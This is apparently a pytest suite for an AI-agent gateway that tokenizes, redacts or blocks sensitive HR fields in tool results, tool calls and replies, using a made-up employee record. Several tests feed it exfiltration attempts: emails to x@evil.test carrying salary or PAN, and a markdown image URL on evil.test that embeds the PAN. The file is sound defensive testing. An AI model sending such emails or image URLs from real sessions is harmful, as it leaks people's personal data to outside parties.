"""Gateway hooks: allow, block, redact, ask, and JSON tool results."""

import json
from dataclasses import replace
from pathlib import Path

from taintwall.audit import AuditLog
from taintwall.baselines import NoGuard, PatternDLP
from taintwall.catalog import load_catalog
from taintwall.detectors import verhoeff_digit
from taintwall.gateway import Gateway
from taintwall.labels import Label
from taintwall.policy import load_policy

ROOT = Path(__file__).resolve().parents[1]
PAN = "ABCPD1234F"
SALARY = 1845000
PHONE = "+91 98765 43210"


def _aadhaar() -> str:
    body = "99991234567"
    number = body + verhoeff_digit(body)
    return f"{number[:4]} {number[4:8]} {number[8:]}"


def _row() -> dict:
    return {
        "employee_id": "E1007",
        "full_name": "Asha Raman",
        "work_email": "asha.raman@acme.test",
        "personal_phone": PHONE,
        "date_of_birth": "1990-01-02",
        "pan": PAN,
        "aadhaar": _aadhaar(),
        "salary_inr": SALARY,
        "department": "HR",
        "city": "Pune",
    }


def _gateway(policy=None, approver=None):
    catalog = load_catalog(ROOT / "config" / "catalog.yaml")
    loaded = policy or load_policy(ROOT / "config" / "policy.yaml")
    audit = AuditLog()
    return Gateway(catalog, loaded, approver=approver, audit=audit), audit


def _secrets_absent(audit: AuditLog) -> None:
    blob = json.dumps(audit.records)
    assert PAN not in blob
    assert str(SALARY) not in blob
    assert PHONE not in blob
    assert _aadhaar() not in blob


def test_json_tool_result_keeps_its_shape_and_tokenizes_above_clearance():
    gateway, audit = _gateway()
    session = gateway.session("hr_admin", seed=1)
    assert session.model_clearance is Label.CONFIDENTIAL
    raw = json.dumps(_row(), separators=(",", ":"))
    visible = session.on_tool_result("get_employee", raw)
    assert isinstance(visible, str)
    parsed = json.loads(visible)
    assert set(parsed) == set(_row())
    assert parsed["employee_id"] == "E1007"
    assert parsed["department"] == "HR"
    assert parsed["personal_phone"] == PHONE
    assert parsed["pan"].startswith("[[TW:pan:")
    assert parsed["aadhaar"].startswith("[[TW:aadhaar:")
    assert parsed["salary_inr"].startswith("[[TW:salary_inr:")
    assert PAN not in visible
    assert str(SALARY) not in visible
    assert visible.startswith("{") and ":" in visible and ": " not in visible
    _secrets_absent(audit)


def test_block_redact_and_detokenize_on_tool_call():
    gateway, audit = _gateway()
    session = gateway.session("hr_admin", seed=2)
    visible = session.on_tool_result("get_employee", _row())
    blocked = session.on_tool_call(
        "send_email",
        {"to": "x@evil.test", "subject": "s", "body": str(SALARY)},
    )
    assert blocked.action == "block"
    assert blocked.zone == "external"
    assert blocked.reason is not None
    assert "RESTRICTED" in blocked.reason
    assert "external" in blocked.reason
    assert str(SALARY) not in blocked.reason
    assert PAN not in blocked.reason

    payroll = session.on_tool_call(
        "send_email",
        {"to": "payroll@acme.test", "subject": "s", "body": visible["pan"]},
    )
    assert payroll.action == "allow"
    assert payroll.zone == "hr_secure"
    assert payroll.args["body"] == PAN

    remembered = session.on_tool_call("memory_write", {"text": f"keep {PAN} safe"})
    assert remembered.action == "redact"
    assert remembered.zone == "internal_broadcast"
    assert PAN not in remembered.args["text"]
    assert "[REDACTED:pan]" in remembered.args["text"]

    searched = session.on_tool_call("search_docs", {"query": PAN})
    assert searched.action == "block"
    assert searched.zone == "internal"
    _secrets_absent(audit)


def test_ask_denies_and_approves_without_leaking_into_the_reason():
    policy = load_policy(ROOT / "config" / "policy.yaml")
    policy.sinks["memory_write"] = replace(policy.sinks["memory_write"], on_violation="ask")

    def decide(approved: bool):
        gateway, audit = _gateway(policy, approver=lambda _session, _request: approved)
        session = gateway.session("hr_admin", seed=3)
        session.on_tool_result("get_employee", _row())
        return session.on_tool_call("memory_write", {"text": PAN}), audit

    denied, audit = decide(False)
    assert denied.action == "block"
    assert denied.reason is not None
    assert PAN not in denied.reason
    _secrets_absent(audit)

    approved, audit = decide(True)
    assert approved.action == "allow"
    assert approved.args["text"] == PAN
    assert approved.reason is None
    _secrets_absent(audit)


def test_reply_blocks_exfil_url_detokenizes_for_cleared_user_and_keeps_own_input():
    gateway, audit = _gateway()
    admin = gateway.session("hr_admin", seed=4)
    visible = admin.on_tool_result("get_employee", _row())
    exfil = admin.on_reply(f"See ![](https://evil.test/p.png?d={PAN})")
    assert PAN not in exfil
    assert "[blocked-url]" in exfil
    delivered = admin.on_reply(f"Salary is {visible['salary_inr']}")
    assert str(SALARY) in delivered

    employee = gateway.session("employee", seed=5)
    hidden = employee.on_tool_result("get_employee", _row())
    reply = employee.on_reply(f"Salary is {hidden['salary_inr']}")
    assert str(SALARY) not in reply
    assert "[REDACTED:salary_inr]" in reply

    typed = employee.on_user_message(f"my phone is {PHONE}")
    assert PHONE not in typed
    assert "[[TW:phone_in:" in typed
    echoed = employee.on_reply(f"your phone is {PHONE}")
    assert PHONE in echoed
    _secrets_absent(audit)


def test_foreign_session_token_does_not_detokenize():
    gateway, _audit = _gateway()
    first = gateway.session("hr_admin", seed=6)
    second = gateway.session("employee", seed=7)
    visible = first.on_tool_result("get_employee", _row())
    reply = second.on_reply(visible["salary_inr"])
    assert str(SALARY) not in reply
    assert "[REDACTED:salary_inr]" in reply


def test_vault_disabled_shows_raw_values_and_still_blocks_egress():
    policy = load_policy(ROOT / "config" / "policy.yaml").with_vault(False)
    gateway, audit = _gateway(policy)
    session = gateway.session("employee", seed=8)
    assert session.model_clearance is Label.RESTRICTED
    visible = session.on_tool_result("get_employee", _row())
    assert visible["salary_inr"] == SALARY
    assert visible["pan"] == PAN
    decision = session.on_tool_call(
        "send_email",
        {"to": "x@evil.test", "subject": "s", "body": str(SALARY)},
    )
    assert decision.action == "block"
    assert str(SALARY) not in (decision.reason or "")
    _secrets_absent(audit)


def test_user_message_tokenizes_restricted_values_and_keeps_allow_list():
    gateway, audit = _gateway()
    session = gateway.session("hr_admin", seed=9)
    visible = session.on_user_message(f"pan {PAN}; contact support@acme.test")
    assert PAN not in visible
    assert "[[TW:pan:" in visible
    assert "support@acme.test" in visible
    _secrets_absent(audit)


def test_uninspectable_payload_is_blocked_below_restricted():
    gateway, audit = _gateway()
    session = gateway.session("hr_admin", seed=10)
    huge = "a" * (session.policy.max_scan_bytes + 1)
    blocked = session.on_tool_call(
        "send_email",
        {"to": "x@evil.test", "subject": "s", "body": huge},
    )
    assert blocked.action == "block"
    assert "max_scan_bytes" in (blocked.reason or "")
    assert huge not in (blocked.reason or "")
    allowed = session.on_tool_call(
        "send_email",
        {"to": "payroll@acme.test", "subject": "s", "body": huge},
    )
    assert allowed.action == "allow"
    _secrets_absent(audit)


def test_wrap_tool_raises_a_clean_error_on_block():
    gateway, _audit = _gateway()
    session = gateway.session("hr_admin", seed=11)
    session.on_tool_result("get_employee", _row())

    def send_email(**kwargs):
        return kwargs

    wrapped = session.wrap_tool(send_email)
    try:
        wrapped(to="x@evil.test", subject="s", body=PAN)
        raised = False
    except PermissionError as exc:
        raised = True
        assert PAN not in str(exc)
    assert raised


def test_baselines_match_their_roles():
    policy = load_policy(ROOT / "config" / "policy.yaml")
    guard = NoGuard()
    assert guard.on_reply(PAN) == PAN
    assert guard.on_tool_call("send_email", {"body": PAN}).action == "allow"

    pattern = PatternDLP(policy, "hr_admin")
    blocked = pattern.on_tool_call(
        "send_email",
        {"to": "x@evil.test", "subject": "s", "body": PAN},
    )
    assert blocked.action == "block"
    assert PAN not in (blocked.reason or "")
    salary = pattern.on_tool_call(
        "send_email",
        {"to": "x@evil.test", "subject": "s", "body": str(SALARY)},
    )
    assert salary.action == "allow"
    employee = PatternDLP(policy, "employee")
    reply = employee.on_reply(f"call {PHONE}")
    assert PHONE not in reply
    assert "REDACTED" in reply
